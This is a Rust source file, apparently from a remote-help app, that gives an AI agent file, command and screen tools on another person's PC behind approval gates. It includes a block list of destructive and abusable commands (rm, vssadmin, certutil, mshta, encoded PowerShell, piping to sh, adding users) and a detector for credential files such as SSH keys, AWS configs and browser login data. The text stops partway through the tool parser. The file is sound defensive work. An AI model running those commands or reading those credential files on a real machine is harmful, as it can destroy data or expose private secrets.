//! One agent working on a friend's PC. The agent gets a handful of tools, each use of one becomes
//! an `Act` that travels to the friend's app, and that app decides whether it may happen.
//! Nothing here opens a port to the network or keeps running once the app is closed.

use std::collections::HashMap;
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
use tokio::net::TcpListener;
use tokio::sync::{mpsc::UnboundedSender, oneshot};

use crate::agent::{Access, What};
use crate::proc::{self, Job, Wake};
use crate::screen::{self, Eyes};

/// Warnings about things nobody may say yes to for you.
pub const never: [&str; 2] =
    ["Careful. This has characters in it that you can't see.", "This file can hold passwords or keys."];

pub const no_screen: &str = "The person at that PC has not turned on the screen for you. Work without it, or ask them with ask_person to turn it on in Duobug.";

/// One thing the agent wants to do on the other PC.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub enum Act {
    About,
    List { path: String },
    Read { path: String, from: usize, lines: usize },
    Find { text: String, path: String },
    Write { path: String, text: String },
    Edit { path: String, old: String, new: String },
    Run { line: String, secs: u64 },
    Output { job: u32, secs: u64 },
    Stop { job: u32 },
    Question { text: String },
    // the rest is only sent to those who turned it on, older versions don't know it.
    // places are counted in the last picture of the whole screen
    Look { screen: usize, part: Option<[i32; 4]>, secs: u64 },
    Click { x: i32, y: i32, on: String, button: String, times: u32 },
    Drag { x: i32, y: i32, to_x: i32, to_y: i32 },
    /// notches of the wheel, down when positive
    Scroll { x: i32, y: i32, by: i32 },
    Type { text: String },
    Keys { keys: String, times: u32 },
    // and these only to those who are new enough: a file from there and a file to there, piece by piece
    Take { path: String, at: u64 },
    Put { path: String, at: u64, data: String, end: bool },
}

/// How much of a file crosses the wire at once, and how large it may be.
const piece: usize = 1_500_000;
const heavy: u64 = 1 << 30;

#[derive(Debug, PartialEq)]
pub enum Gate {
    Go,
    Ask,
    No,
}

impl Act {
    /// What it is called for the people, and the part worth reading.
    pub fn say(&self) -> (&'static str, String) {
        match self {
            Act::About => ("Look at the PC", String::new()),
            Act::List { path } => ("Look in a folder", if path.is_empty() { ".".into() } else { path.clone() }),
            Act::Read { path, .. } => ("Read a file", path.clone()),
            Act::Find { text, .. } => ("Search the files", text.clone()),
            Act::Write { path, text } => ("Write a file", format!("{path}\n{}", signed(text, '+'))),
            Act::Edit { path, old, new } => ("Edit a file", format!("{path}\n{}{}", signed(old, '-'), signed(new, '+'))),
            Act::Run { line, .. } => ("Run a command", line.clone()),
            Act::Output { .. } => ("Read what a command printed", String::new()),
            Act::Stop { .. } => ("Stop a command", String::new()),
            Act::Question { text } => ("Ask a question", text.clone()),
            Act::Look { .. } => ("Look at the screen", String::new()),
            Act::Click { x, y, on, button, times } => {
                let name = match (button.as_str(), times) {
                    ("right", _) => "Right-click",
                    ("middle", _) => "Middle-click",
                    (_, 0 | 1) => "Click",
                    _ => "Double-click",
                };
                (name, format!("{on}\nat {x}, {y}").trim().into())
            }
            Act::Take { path, .. } => ("Copy a file from here", path.clone()),
            Act::Put { path, .. } => ("Copy a file to here", path.clone()),
            Act::Drag { x, y, to_x, to_y } => ("Drag with the mouse", format!("from {x}, {y} to {to_x}, {to_y}")),
            Act::Scroll { by, .. } => ("Scroll", if *by < 0 { "up" } else { "down" }.into()),
            Act::Type { text } => ("Type on the keyboard", text.clone()),
            Act::Keys { keys, times: 0 | 1 } => ("Press keys", keys.clone()),
            Act::Keys { keys, times } => ("Press keys", format!("{keys}, {times} times")),
        }
    }

    /// It needs the screen, which is off unless the person there turns it on.
    pub fn screen(&self) -> bool {
        matches!(self, Act::Look { .. }) || self.what() == What::Screen
    }

    pub fn what(&self) -> What {
        match self {
            Act::Write { .. } | Act::Edit { .. } | Act::Put { .. } => What::Edit,
            Act::Run { .. } => What::Run,
            Act::Question { .. } => What::Question,
            Act::Click { .. } | Act::Drag { .. } | Act::Scroll { .. } | Act::Type { .. } | Act::Keys { .. } => What::Screen,
            _ => What::Other,
        }
    }

    fn path(&self) -> Option<&str> {
        match self {
            Act::List { path }
            | Act::Read { path, .. }
            | Act::Find { path, .. }
            | Act::Write { path, .. }
            | Act::Edit { path, .. }
            | Act::Take { path, .. }
            | Act::Put { path, .. } => Some(path),
            _ => None,
        }
    }

    /// What a yes for the whole session covers: every edit in the folder and every click, but only this one command.
    pub fn key(&self, dir: &Path) -> String {
        match self {
            Act::Run { line, .. } => format!("run {line}"),
            Act::Type { text } if risky(text) || sly(text) => format!("type {text}"),
            a if a.what() == What::Screen => "screen".into(),
            Act::Write { path, .. } | Act::Edit { path, .. } | Act::Put { path, .. } => match plain_edit(dir, path) {
                true => "edit".into(),
                false => format!("edit {path}"),
            },
            a => format!("look {}", a.path().unwrap_or_default()),
        }
    }

    /// What to look out for before saying yes.
    pub fn warn(&self, dir: &Path) -> &'static str {
        match self {
            Act::Run { line: s, .. } | Act::Type { text: s } if sly(s) => never[0],
            Act::Run { line: s, .. } | Act::Type { text: s } if risky(s) => {
                "Look closely. This kind of command can delete things, change the system or open private files."
            }
            Act::Run { line, .. } if line.len() > 400 || line.lines().count() > 6 => {
                "This is long. Scroll down and read all of it."
            }
            _ => match self.path() {
                Some(p) if hidden(dir, p) => never[1],
                Some(p) if place(dir, p).is_none() => "This is outside the folder you picked.",
                _ => "",
            },
        }
    }

    /// The rest of a file that was already let through. A new one always starts at 0.
    pub fn more(&self) -> bool {
        matches!(self, Act::Take { at, .. } | Act::Put { at, .. } if *at > 0)
    }

    /// Older versions don't know it.
    pub fn late(&self) -> bool {
        matches!(self, Act::Take { .. } | Act::Put { .. })
    }

    /// Whether it may happen on this PC, decided here and never by the other side.
    pub fn gate(&self, access: Access, dir: &Path) -> Gate {
        match self {
            Act::About | Act::Output { .. } | Act::Stop { .. } | Act::Look { .. } => Gate::Go,
            Act::Question { .. } => Gate::Ask,
            Act::List { path } | Act::Read { path, .. } | Act::Find { path, .. } | Act::Take { path, .. } => {
                if place(dir, path).is_some() && !hidden(dir, path) { Gate::Go } else { Gate::Ask }
            }
            _ if access == Access::Read => Gate::No,
            _ if access == Access::Ask => Gate::Ask,
            Act::Write { path, .. } | Act::Edit { path, .. } | Act::Put { path, .. } => {
                if plain_edit(dir, path) {
                    Gate::Go
                } else {
                    Gate::Ask
                }
            }
            Act::Run { line: s, .. } | Act::Type { text: s } => {
                if risky(s) || sly(s) {
                    Gate::Ask
                } else {
                    Gate::Go
                }
            }
            _ => Gate::Go,
        }
    }
}

fn signed(s: &str, sign: char) -> String {
    let mut out: String = s.lines().take(200).map(|l| format!("{sign} {l}\n")).collect();
    if s.lines().count() > 200 {
        out += "...\n";
    }
    out
}

/// Where a path leads, following links, or None when that is not inside `dir`.
fn place(dir: &Path, p: &str) -> Option<PathBuf> {
    let full = full(dir, p)?;
    full.starts_with(dir.canonicalize().ok()?).then_some(full)
}

/// The real place of a path, also for a file that does not exist yet.
fn full(dir: &Path, p: &str) -> Option<PathBuf> {
    // even looking at a path on another computer would sign in there
    if p.trim().replace('\\', "/").starts_with("//") {
        return None;
    }
    let p = dir.join(p.trim());
    let mut have = p.as_path();
    let mut rest = vec![];
    loop {
        if let Ok(real) = have.canonicalize() {
            return Some(rest.iter().rev().fold(real, |a, b| a.join(b)));
        }
        // ".." after something that is not there could lead anywhere
        let Some(Component::Normal(name)) = have.components().next_back() else { return None };
        rest.push(name.to_owned());
        have = have.parent()?;
    }
}

fn plain_edit(dir: &Path, p: &str) -> bool {
    let (Some(at), Ok(root)) = (place(dir, p), dir.canonicalize()) else { return false };
    // folders like .git and .vscode hold things that run by themselves
    let odd = |c: Component| c.as_os_str().to_string_lossy().starts_with('.');
    !hidden(dir, p) && !at.strip_prefix(root).is_ok_and(|r| r.components().any(odd))
}

/// Files people keep passwords and keys in.
fn secret(p: &str) -> bool {
    let p = p.to_lowercase().replace('\\', "/");
    let name = p.rsplit('/').next().unwrap_or_default();
    // Windows opens "a.key." and "a.key::$DATA" as a.key
    let name = name.split(':').next().unwrap_or_default().trim_end_matches(['.', ' ']);
    name.starts_with(".env")
        || [".pem", ".key", ".pfx", ".p12", ".kdbx", ".ppk"].iter().any(|e| name.ends_with(e))
        || ["id_rsa", "id_ed25519", "credentials", "login data", "cookies", ".npmrc", ".netrc", ".git-credentials"]
            .iter()
            .any(|n| name.starts_with(n))
        || p.split('/').any(|s| matches!(s, ".ssh" | ".aws" | ".gnupg"))
}

/// The same, also when it is reached by another name.
fn hidden(dir: &Path, p: &str) -> bool {
    secret(p) || full(dir, p).is_some_and(|f| secret(&f.to_string_lossy()))
}

/// Characters that don't show, or make text look like something else.
fn sly(s: &str) -> bool {
    s.chars().any(|c| {
        c.is_control() && !matches!(c, '\n' | '\r' | '\t')
            || matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}')
    })
}

/// Commands that ask even with free access. It can't catch everything, so it is a second look and not a wall.
fn risky(line: &str) -> bool {
    let l = format!(" {} ", line.to_lowercase().replace(['"', '\'', '`', '^'], ""));
    let words: Vec<&str> = l.split(|c: char| !(c.is_alphanumeric() || "-_.:".contains(c))).collect();
    let has = |w: &str| words.contains(&w);
    [
        "rm",
        "del",
        "erase",
        "rd",
        "rmdir",
        "remove-item",
        "ri",
        "format",
        "diskpart",
        "mkfs",
        "dd",
        "shutdown",
        "stop-computer",
        "restart-computer",
        "reboot",
        "reg",
        "reg.exe",
        "regedit",
        "set-itemproperty",
        "schtasks",
        "schtasks.exe",
        "crontab",
        "runas",
        "sudo",
        "su",
        "pkexec",
        "iex",
        "invoke-expression",
        "certutil",
        "bitsadmin",
        "mshta",
        "netsh",
        "sc.exe",
        "new-service",
        "set-mppreference",
        "takeown",
        "icacls",
        "chmod",
        "chown",
        "cmdkey",
        "vaultcmd",
        "bcdedit",
        "vssadmin",
        "wmic",
        "-enc",
        "-encodedcommand",
        "-ec",
        "clear-content",
        "set-executionpolicy",
        "useradd",
        "passwd",
    ]
    .iter()
    .any(|w| has(w))
        || [
            "| sh",
            "|sh",
            "| bash",
            "|bash",
            "-verb",
            "net user",
            "net localgroup",
            "frombase64string",
            "register-scheduledtask",
            "currentversion\\run",
            "git push",
            "git reset --hard",
            "git clean",
        ]
        .iter()
        .any(|w| l.contains(w))
        || line.split_whitespace().any(|w| secret(w.trim_matches(['"', '\''])))
}

pub enum Ev {
    /// more output of a command that is still going
    Part {
        id: u64,
        text: String,
    },
    Done {
        id: u64,
        ok: bool,
        text: String,
        pics: Vec<String>,
    },
    /// what the screen looks like now, for the person who watches
    Frame(String),
}

/// Does what was allowed. Dropping it stops every command it started.
pub struct Hands {
    dir: PathBuf,
    access: Access,
    jobs: HashMap<u32, Arc<Job>>,
    last: u32,
    screen: bool,
    eyes: Arc<Mutex<Eyes>>,
    /// tells the hands on the mouse and keyboard to let go
    off: Arc<AtomicBool>,
    tx: UnboundedSender<Ev>,
}

impl Drop for Hands {
    fn drop(&mut self) {
        self.stop();
    }
}

impl Hands {
    pub fn new(dir: PathBuf, access: Access, screen: bool, tx: UnboundedSender<Ev>) -> Self {
        Self { dir, access, jobs: HashMap::new(), last: 0, screen, eyes: Default::default(), off: Default::default(), tx }
    }

    pub fn screen(&mut self, on: bool) {
        self.screen = on;
        if !on {
            self.let_go();
        }
    }

    fn let_go(&mut self) {
        std::mem::take(&mut self.off).store(true, Ordering::Relaxed);
    }

    pub fn access(&mut self, a: Access) {
        self.access = a;
    }

    pub fn stop(&mut self) {
        self.let_go();
        for (_, j) in self.jobs.drain() {
            j.stop();
        }
    }

    /// One picture for the person who watches, and not more than a few each second.
    pub fn frame(&self) {
        if !self.screen {
            return;
        }
        let (eyes, off, tx) = (self.eyes.clone(), self.off.clone(), self.tx.clone());
        tokio::task::spawn_blocking(move || {
            std::thread::sleep(Duration::from_millis(150));
            if let Ok((_, Some(pic))) = screen::run(&Act::Look { screen: 0, part: None, secs: 0 }, &eyes, &off) {
                let _ = tx.send(Ev::Frame(pic));
            }
        });
    }

    pub fn start(&mut self, id: u64, act: Act) {
        let (dir, tx) = (self.dir.clone(), self.tx.clone());
        let end = move |r: Result<String, String>| {
            let (ok, text) = match r {
                Ok(t) => (true, t),
                Err(t) => (false, t),
            };
            let _ = tx.send(Ev::Done { id, ok, text, pics: vec![] });
        };
        match act {
            Act::Take { path, at } => {
                let tx = self.tx.clone();
                tokio::task::spawn_blocking(move || {
                    let (ok, text, pics) = match full(&dir, &path).ok_or("That path can't be used.".into()).and_then(|f| cut(&f, at)) {
                        Ok((data, size)) => (true, size.to_string(), vec![data]),
                        Err(e) => (false, e, vec![]),
                    };
                    let _ = tx.send(Ev::Done { id, ok, text, pics });
                });
            }
            a if a.screen() => {
                if !self.screen {
                    return end(Err(no_screen.into()));
                }
                let (eyes, off, tx) = (self.eyes.clone(), self.off.clone(), self.tx.clone());
                tokio::task::spawn_blocking(move || {
                    let (ok, (text, pic)) = match screen::run(&a, &eyes, &off) {
                        Ok(r) => (true, r),
                        Err(e) => (false, (e, None)),
                    };
                    let _ = tx.send(Ev::Done { id, ok, text, pics: pic.into_iter().collect() });
                });
            }
            Act::Run { line, secs } => {
                self.last += 1;
                let wake: Wake = Arc::new(|| {});
                let j = Arc::new(proc::job(&tokio::runtime::Handle::current(), &line, command(&line, &dir), wake));
                self.jobs.insert(self.last, j.clone());
                tokio::spawn(follow(j, self.last, id, secs, self.tx.clone()));
            }
            Act::Output { job, secs } => match self.jobs.get(&job) {
                Some(j) => {
                    tokio::spawn(follow(j.clone(), job, id, secs, self.tx.clone()));
                }
                None => end(Err(format!("There is no command number {job}."))),
            },
            Act::Stop { job } => match self.jobs.remove(&job) {
                Some(j) => {
                    j.stop();
                    end(Ok("Stopped.".into()));
                }
                None => end(Err(format!("There is no command number {job}."))),
            },
            act => {
                let (access, about) = (self.access, act == Act::About);
                let see = if self.screen { "The screen tools are on." } else { "The screen tools are off." };
                tokio::task::spawn_blocking(move || {
                    let r = files(&dir, access, act);
                    end(if about { r.map(|t| format!("{see}\n{t}")) } else { r })
                });
            }
        }
    }
}

fn command(line: &str, dir: &Path) -> tokio::process::Command {
    let mut c = match cfg!(windows) {
        // so Arabic and other letters come out right, and the exit code is the one of the program
        true => proc::script(&format!(
            "[Console]::OutputEncoding=[Text.Encoding]::UTF8;$ProgressPreference='SilentlyContinue'\n{line}\nif($LASTEXITCODE){{exit $LASTEXITCODE}}"
        )),
        false => proc::script(line),
    };
    c.current_dir(dir);
    c
}

/// Waits for a command up to `secs`, and shows what it prints on the way.
async fn follow(j: Arc<Job>, job: u32, id: u64, secs: u64, tx: UnboundedSender<Ev>) {
    let t = std::time::Instant::now();
    let mut shown = 0;
    let mut n = 0;
    while j.over().is_none() && t.elapsed() < Duration::from_secs(secs) {
        tokio::time::sleep(Duration::from_millis(80)).await;
        n += 1;
        if n % 6 == 0 {
            let text = j.out.lock().unwrap().text();
            if text.len() != shown {
                shown = text.len();
                let _ = tx.send(Ev::Part { id, text: tail(&text, 3000) });
            }
        }
    }
    let text = tail(&j.out.lock().unwrap().text(), 24_000);
    let (ok, head) = match j.over() {
        Some(c) => (c == 0, format!("Exit code {c}")),
        None => {
            (true, format!("Still running as command number {job}. Use command_output to read more or stop_command to end it"))
        }
    };
    let _ = tx.send(Ev::Done {
        id,
        ok,
        text: if text.is_empty() { format!("{head}. It printed nothing.") } else { format!("{head}\n{text}") },
        pics: vec![],
    });
}

/// The end of a long text, where errors usually are.
pub fn tail(s: &str, most: usize) -> String {
    if s.len() <= most {
        return s.into();
    }
    let mut at = s.len() - most;
    while !s.is_char_boundary(at) {
        at += 1;
    }
    format!("[the start is cut]\n{}", &s[at..])
}

fn files(dir: &Path, access: Access, act: Act) -> Result<String, String> {
    let at = |p: &str| full(dir, p).ok_or_else(|| format!("{p} is not a path that can be used."));
    let bad = |e: std::io::Error| e.to_string();
    match act {
        Act::About => {
            let may = match access {
                Access::Read => "You may only look at files in the folder. Changes and commands are refused.",
                Access::Ask => "You may look around the folder. The person there approves every change and command.",
                Access::Edit | Access::Full => {
                    "You may change files in the folder and run commands. Risky ones wait for a yes from the person there."
                }
            };
            let shell = if cfg!(windows) { "Windows PowerShell" } else { "bash" };
            Ok(format!(
                "System: {} {}\nFolder: {}\nCommands run in: {shell}\n{may}\n\n{}",
                std::env::consts::OS,
                std::env::consts::ARCH,
                dir.display(),
                list(dir).unwrap_or_default()
            ))
        }
        Act::List { path } => list(&at(&path)?),
        Act::Read { path, from, lines } => {
            let raw = std::fs::read(at(&path)?).map_err(bad)?;
            if raw.iter().take(8000).any(|b| *b == 0) {
                return Err(format!("This is not a text file. It has {} bytes.", raw.len()));
            }
            let s = String::from_utf8_lossy(&raw);
            let all = s.lines().count();
            let from = from.max(1);
            let part: Vec<&str> = s.lines().skip(from - 1).take(lines.clamp(1, 2000)).collect();
            let mut out = part.join("\n");
            if out.len() > 80_000 {
                out = tail(&out, 80_000);
            }
            Ok(format!("Lines {from} to {} of {all}\n{out}", from + part.len().saturating_sub(1)))
        }
        Act::Find { text, path } => {
            let (root, want) = (at(&path)?, text.to_lowercase());
            let mut hits = vec![];
            for e in ignore::WalkBuilder::new(&root).build().flatten().filter(|e| e.file_type().is_some_and(|t| t.is_file())) {
                let name = e.path().strip_prefix(&root).unwrap_or(e.path()).to_string_lossy().replace('\\', "/");
                if secret(&name) || e.metadata().map_or(true, |m| m.len() > 2_000_000) {
                    continue;
                }
                if name.to_lowercase().contains(&want) {
                    hits.push(name.clone());
                }
                let Ok(s) = std::fs::read_to_string(e.path()) else { continue };
                for (n, l) in s.lines().enumerate().filter(|(_, l)| l.to_lowercase().contains(&want)).take(20) {
                    hits.push(format!("{name}:{}: {}", n + 1, l.trim().chars().take(200).collect::<String>()));
                }
                if hits.len() > 200 {
                    hits.push("There is more, search for something narrower.".into());
                    break;
                }
            }
            Ok(if hits.is_empty() { "Nothing found.".into() } else { hits.join("\n") })
        }
        Act::Write { path, text } => {
            let f = at(&path)?;
            if let Some(d) = f.parent() {
                std::fs::create_dir_all(d).map_err(bad)?;
            }
            std::fs::write(f, text).map_err(bad)?;
            Ok("Written.".into())
        }
        Act::Edit { path, old, new } => {
            let f = at(&path)?;
            let s = std::fs::read_to_string(&f).map_err(bad)?;
            // agents write \n, and the file may use the Windows kind
            let win = s.contains("\r\n");
            let fit = |t: &str| if win { t.replace("\r\n", "\n").replace('\n', "\r\n") } else { t.to_owned() };
            let old = fit(&old);
            match s.matches(&old).count() {
                _ if old.is_empty() => Err("The old text is empty. Use write_file for a new file.".into()),
                0 => Err("The old text is not in the file. Read it again.".into()),
                1 => std::fs::write(f, s.replacen(&old, &fit(&new), 1)).map_err(bad).map(|_| "Edited.".into()),
                n => Err(format!("The old text is in the file {n} times. Add lines around it.")),
            }
        }
        Act::Put { path, at: from, data, end } => add(&at(&path)?, from, &data, end),
        _ => Err("Not a file".into()),
    }
}

/// A piece of a file in base64, and the size of all of it.
fn cut(f: &Path, at: u64) -> Result<(String, u64), String> {
    use std::io::{Read, Seek, SeekFrom};
    let bad = |e: std::io::Error| e.to_string();
    let mut f = std::fs::File::open(f).map_err(bad)?;
    let m = f.metadata().map_err(bad)?;
    if !m.is_file() || m.len() > heavy {
        return Err(if m.is_file() { "This file is too large to copy, 1 GB is the most." } else { "This is not a file. Pack a folder first." }.into());
    }
    let mut b = vec![];
    f.seek(SeekFrom::Start(at)).map_err(bad)?;
    f.take(piece as u64).read_to_end(&mut b).map_err(bad)?;
    Ok((data_encoding::BASE64.encode(&b), m.len()))
}

/// Puts the next piece into a file beside the real one, which takes its place at the end.
fn add(f: &Path, at: u64, data: &str, end: bool) -> Result<String, String> {
    use std::io::Write;
    let bad = |e: std::io::Error| e.to_string();
    let b = data_encoding::BASE64.decode(data.as_bytes()).map_err(|e| e.to_string())?;
    let mut name = f.file_name().ok_or("This path has no file name.")?.to_owned();
    name.push(".part");
    let part = f.with_file_name(name);
    if at == 0 {
        std::fs::create_dir_all(f.parent().ok_or("This path has no folder.")?).map_err(bad)?;
        let _ = std::fs::remove_file(&part);
    }
    let mut o = std::fs::OpenOptions::new().create(at == 0).append(true).open(&part).map_err(bad)?;
    if o.metadata().map_err(bad)?.len() != at || at + b.len() as u64 > heavy {
        return Err("The copy got mixed up. Start it again.".into());
    }
    o.write_all(&b).map_err(bad)?;
    drop(o);
    if end {
        std::fs::rename(&part, f).map_err(bad)?;
        crate::desktop::mark(f);
    }
    Ok("Copied.".into())
}

fn list(d: &Path) -> Result<String, String> {
    let mut v: Vec<String> = std::fs::read_dir(d)
        .map_err(|e| e.to_string())?
        .flatten()
        .map(|e| {
            let name = e.file_name().to_string_lossy().into_owned();
            match e.metadata() {
                Ok(m) if m.is_dir() => format!("{name}/"),
                Ok(m) => format!("{name}  {} bytes", m.len()),
                _ => name,
            }
        })
        .collect();
    v.sort_by_key(|n| (!n.ends_with('/'), n.to_lowercase()));
    let more = v.len().saturating_sub(400);
    v.truncate(400);
    if more > 0 {
        v.push(format!("and {more} more"));
    }
    Ok(if v.is_empty() { "The folder is empty.".into() } else { v.join("\n") })
}

/// A tool the agent used, waiting for its answer.
pub struct Call {
    /// whose PC, may be empty when there is only one
    pub pc: String,
    pub why: String,
    pub act: Act,
    pub back: Back,
}

/// Takes the answer to the agent: if it worked, the text and maybe pictures.
pub struct Back(oneshot::Sender<(bool, String, Vec<String>)>);

impl Back {
    /// Nobody waits for it, a person did this.
    pub fn none() -> Self {
        Self(oneshot::channel().0)
    }

    pub fn send(self, (ok, text): (bool, String)) -> bool {
        self.show(ok, text, vec![])
    }

    pub fn show(self, ok: bool, text: String, pics: Vec<String>) -> bool {
        self.0.send((ok, text, pics)).is_ok()
    }
}

/// Set by tests, where the running program is not the app.
pub static program: std::sync::OnceLock<PathBuf> = std::sync::OnceLock::new();

/// Where the agent's tools come in: a port only this PC can reach, and only with the key.
/// Closes when dropped.
pub struct Door {
    port: u16,
    key: String,
    task: tokio::task::JoinHandle<()>,
}

impl Drop for Door {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(self.list());
        self.task.abort();
    }
}

impl Door {
    /// `dir` is where files copied from the other PC may go.
    pub fn open(dir: PathBuf, tx: UnboundedSender<Call>) -> std::io::Result<Self> {
        let l = std::net::TcpListener::bind(("127.0.0.1", 0))?;
        l.set_nonblocking(true)?;
        let port = l.local_addr()?.port();
        let l = TcpListener::from_std(l)?;
        let key = data_encoding::HEXLOWER.encode(&iroh::SecretKey::generate().to_bytes());
        let k = key.clone();
        let task = tokio::spawn(async move {
            // goes with the door, and takes every open line along
            let mut open = tokio::task::JoinSet::new();
            while let Ok((s, _)) = l.accept().await {
                open.spawn(talk(s, k.clone(), dir.clone(), tx.clone()));
            }
        });
        Ok(Self { port, key, task })
    }

    /// The file that tells Claude about the tools.
    pub fn list(&self) -> PathBuf {
        crate::store::root().join("remote").join(format!("tools-{}.json", self.port))
    }

    /// The program an agent starts to reach the tools, which is this one with another job.
    pub fn program(&self) -> (String, [(&'static str, String); 2]) {
        let exe = program.get().cloned().or_else(|| std::env::current_exe().ok()).unwrap_or_default();
        (exe.to_string_lossy().into_owned(), [("DUOBUG_PORT", self.port.to_string()), ("DUOBUG_KEY", self.key.clone())])
    }
}

/// `duobug --tools`: passes lines between the agent that started it and the app.
pub fn pipe() {
    use std::io::{Write, copy};
    let var = |k| std::env::var(k).unwrap_or_default();
    let Ok(mut s) = std::net::TcpStream::connect(("127.0.0.1", var("DUOBUG_PORT").parse().unwrap_or(0))) else { return };
    let _ = writeln!(s, "{}", var("DUOBUG_KEY"));
    let Ok(mut up) = s.try_clone() else { return };
    std::thread::spawn(move || {
        let _ = copy(&mut std::io::stdin(), &mut up);
        std::process::exit(0);
    });
    let mut out = std::io::stdout();
    let mut buf = [0u8; 8192];
    while let Ok(n) = std::io::Read::read(&mut s, &mut buf) {
        if n == 0 || out.write_all(&buf[..n]).is_err() || out.flush().is_err() {
            break;
        }
    }
}

async fn talk(s: tokio::net::TcpStream, key: String, dir: PathBuf, tx: UnboundedSender<Call>) {
    let (r, w) = s.into_split();
    let mut lines = BufReader::new(r).lines();
    match tokio::time::timeout(Duration::from_secs(10), lines.next_line()).await {
        Ok(Ok(Some(k))) if k.trim() == key => {}
        _ => return,
    }
    let w = Arc::new(tokio::sync::Mutex::new(w));
    let mut open = tokio::task::JoinSet::new();
    while let Ok(Some(l)) = lines.next_line().await {
        let Ok(v) = serde_json::from_str::<Value>(&l) else { continue };
        if v["id"].is_null() {
            continue;
        }
        let (w, dir, tx) = (w.clone(), dir.clone(), tx.clone());
        // side by side, a slow command must not hold up the rest
        open.spawn(async move {
            let mut a = json!({"jsonrpc": "2.0", "id": v["id"]});
            match answer(&v, &dir, &tx).await {
                Ok(r) => a["result"] = r,
                Err(e) => a["error"] = json!({"code": -32601, "message": e}),
            }
            let _ = w.lock().await.write_all(format!("{a}\n").as_bytes()).await;
        });
    }
}

/// Gives one thing to the app and waits for what came of it.
async fn ask(tx: &UnboundedSender<Call>, a: &Value, act: Act) -> (bool, String, Vec<String>) {
    let (back, got) = oneshot::channel();
    let word = |k: &str| a[k].as_str().unwrap_or_default().trim().to_owned();
    let _ = tx.send(Call { pc: word("pc"), why: word("why"), act, back: Back(back) });
    got.await.unwrap_or((false, "You were stopped. End your turn now.".into(), vec![]))
}

/// Copies a file between the two PCs.
async fn copy(out: bool, a: &Value, dir: &Path, tx: &UnboundedSender<Call>) -> Result<String, String> {
    let need = |k: &str| a[k].as_str().map(|s| s.to_owned()).filter(|s| !s.trim().is_empty()).ok_or(format!("{k} is missing"));
    let (from, to) = (need("from")?, need("to")?);
    let here = if out { &from } else { &to };
    if hidden(dir, here) {
        return Err("That file can hold passwords or keys, so it is not copied.".into());
    }
    let mut at = 0u64;
    if out {
        let f = full(dir, &from).ok_or("The path on this PC can't be used.")?;
        loop {
            let (data, size) = cut(&f, at)?;
            let next = (at + piece as u64).min(size);
            let end = next >= size;
            let (ok, text, _) = ask(tx, a, Act::Put { path: to.clone(), at, data, end }).await;
            if !ok {
                return Err(text);
            }
            if end {
                return Ok(format!("Copied, {size} bytes."));
            }
            at = next;
        }
    }
    if !plain_edit(dir, &to) {
        return Err(format!("On this PC it can only go into {}. Move it from there if you need it somewhere else.", dir.display()));
    }
    let f = full(dir, &to).ok_or("The path on this PC can't be used.")?;
    loop {
        let (ok, text, data) = ask(tx, a, Act::Take { path: from.clone(), at }).await;
        let size: u64 = match text.parse() {
            Ok(n) if ok => n,
            _ => return Err(text),
        };
        let data = data.into_iter().next().unwrap_or_default();
        let got = data_encoding::BASE64.decode(data.as_bytes()).map_or(0, |b| b.len() as u64);
        if got == 0 && at < size {
            return Err("The file changed while it was copied.".into());
        }
        let end = at + got >= size;
        add(&f, at, &data, end)?;
        if end {
            return Ok(format!("Copied to {}, {size} bytes.", f.display()));
        }
        at += got;
    }
}

async fn answer(v: &Value, dir: &Path, tx: &UnboundedSender<Call>) -> Result<Value, String> {
    let p = &v["params"];
    Ok(match v["method"].as_str().unwrap_or_default() {
        "initialize" => json!({
            "protocolVersion": p["protocolVersion"].as_str().unwrap_or("2025-06-18"),
            "capabilities": {"tools": {}},
            "serverInfo": {"name": "friend", "title": "Your friend's PC", "version": env!("CARGO_PKG_VERSION")}
        }),
        "ping" => json!({}),
        "tools/list" => json!({"tools": tools()}),
        "tools/call" => {
            let a = &p["arguments"];
            let name = p["name"].as_str().unwrap_or_default();
            let (ok, text, pics) = match name {
                "copy_to_pc" | "copy_from_pc" => match copy(name == "copy_to_pc", a, dir, tx).await {
                    Ok(t) => (true, t, vec![]),
                    Err(e) => (false, e, vec![]),
                },
                _ => match parse(name, a) {
                    Err(e) => (false, e, vec![]),
                    Ok(act) => ask(tx, a, act).await,
                },
            };
            let mut all = vec![json!({"type": "text", "text": text})];
            for p in pics {
                all.push(json!({"type": "image", "data": p, "mimeType": "image/jpeg"}));
            }
            json!({"content": all, "isError": !ok})
        }
        _ => return Err("not supported".into()),
    })
}

fn parse(name: &str, a: &Value) -> Result<Act, String> {
    let opt = |k: &str| a[k].as_str().unwrap_or_default().to_owned();
    let need = |k: &str| a[k].as_str().map(|s| s.to_owned()).ok_or(format!("{k} is missing"));
    let num = |k: &str, or: u64| a[k].as_u64().unwrap_or(or);
    let int = |k: &str| a[k].as_f64().map(|n| n.clamp(-1e6, 1e6) as i32);
    let at = |k: &str| int(k).ok_or(format!("{k} is missing"));
    Ok(match name {
        "about_pc" => Act::About,
        "list_files" => Act::List { path: opt("path") },
        "read_file" => Act::Read { path: need("path")?, from: num("from_line", 1) as usize, lines: num("lines", 500) as usize },
        "search_files" => Act::Find { text: need("text")?, path: opt("path") },
        "write_file" => match need("content")? {
            t if t.len() > 2_000_000 => return Err("That is too long for one file.".into()),
            text => Act::Write { path: need("path")?, text },
        },
        "edit_file" => Act::Edit { path: need("path")?, old: need("old_text")?, new: need("new_text")? },
        "run_command" => Act::Run { line: need("command")?, secs: num("wait_seconds", 120).min(1800) },
        "command_output" => Act::Output { job: num("number", 0) as u32, secs: num("wait_seconds", 0).min(1800) },
        "stop_command" => Act::Stop { job: num("number", 0) as u32 },
        "ask_person" => Act::Question { text: need("question")? },
        "look_at_screen" => Act::Look {
            screen: num("screen", 0).min(99) as usize,
            part: match (int("x"), int("y"), int("width"), int("height")) {
                (Some(x), Some(y), Some(w), Some(h)) if w > 0 && h > 0 => Some([x, y, w, h]),
                _ => None,
            },
            secs: num("wait_seconds", 0).min(60),
        },
        "click" => Act::Click {
            x: at("x")?,
            y: at("y")?,
            on: need("on")?,
            button: opt("button").to_lowercase(),
            times: num("times", 1).clamp(1, 3) as u32,
        },
